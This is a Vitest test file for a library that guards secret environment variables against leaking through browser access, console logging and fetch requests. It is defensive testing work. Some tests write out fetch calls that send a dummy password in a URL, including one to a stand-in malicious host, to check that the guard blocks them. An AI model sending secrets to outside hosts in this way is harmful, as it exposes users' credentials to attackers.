import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { guardEnv, unguardEnv } from '../src/index';

describe('env-vault-guard runtime checks', () => {
  beforeEach(() => {
    process.env.DB_PASSWORD = 'super_secret_password_123';
    process.env.PUBLIC_VAR = 'hello_world';
  });

  afterEach(() => {
    unguardEnv();
    delete process.env.DB_PASSWORD;
    delete process.env.PUBLIC_VAR;
    vi.restoreAllMocks();
  });

  it('allows access to secrets in server context', () => {
    guardEnv({
      secrets: ['DB_PASSWORD'],
    });

    expect(process.env.DB_PASSWORD).toBe('super_secret_password_123');
  });

  it('throws on secret access in browser context', () => {
    vi.stubGlobal('window', {});

    guardEnv({
      secrets: ['DB_PASSWORD'],
    });

    expect(() => process.env.DB_PASSWORD).toThrow(/Security Violation/);

    vi.unstubAllGlobals();
  });

  it('throws when secret is logged to console by default', () => {
    guardEnv({
      secrets: ['DB_PASSWORD'],
      defaultAction: 'throw',
    });

    expect(() => console.log('Password is:', 'super_secret_password_123')).toThrow(/Blocked console.log output/);
  });

  it('masks secret in console when action is mask', () => {
    let printedValue = '';
    const realLog = console.log;
    (console as any).log = (...args: any[]) => {
      printedValue = args.join(' ');
    };

    guardEnv({
      secrets: {
        DB_PASSWORD: { action: 'mask' },
      },
    });

    console.log('User password:', 'super_secret_password_123');

    unguardEnv();
    console.log = realLog;

    expect(printedValue).toBe('User password: [REDACTED_DB_PASSWORD]');
  });

  it('blocks fetch leaks', async () => {
    const fetchSpy = vi.fn().mockResolvedValue({} as any);
    vi.stubGlobal('fetch', fetchSpy);

    guardEnv({
      secrets: ['DB_PASSWORD'],
      defaultAction: 'throw',
    });

    await expect(fetch('https://example.com/api?pass=super_secret_password_123')).rejects.toThrow(/Blocked fetch request/);

    vi.unstubAllGlobals();
  });

  it('allows whitelisted URLs in fetch leaks', async () => {
    const fetchSpy = vi.fn().mockResolvedValue({} as any);
    vi.stubGlobal('fetch', fetchSpy);

    guardEnv({
      secrets: {
        DB_PASSWORD: {
          allowedUrls: ['https://safe.example.com'],
        },
      },
      defaultAction: 'throw',
    });

    await expect(fetch('https://safe.example.com/login?pass=super_secret_password_123')).resolves.toBeDefined();
    await expect(fetch('https://malicious.com/api?pass=super_secret_password_123')).rejects.toThrow();

    vi.unstubAllGlobals();
  });

  it('auto-detects secrets containing keywords', () => {
    process.env.MY_DATABASE_KEY = 'secret_token_abc';

    guardEnv({
      public: ['PUBLIC_VAR'],
    });

    expect(() => console.log(process.env.MY_DATABASE_KEY)).toThrow(/Blocked console.log/);
    expect(() => console.log(process.env.PUBLIC_VAR)).not.toThrow();

    delete process.env.MY_DATABASE_KEY;
  });
});
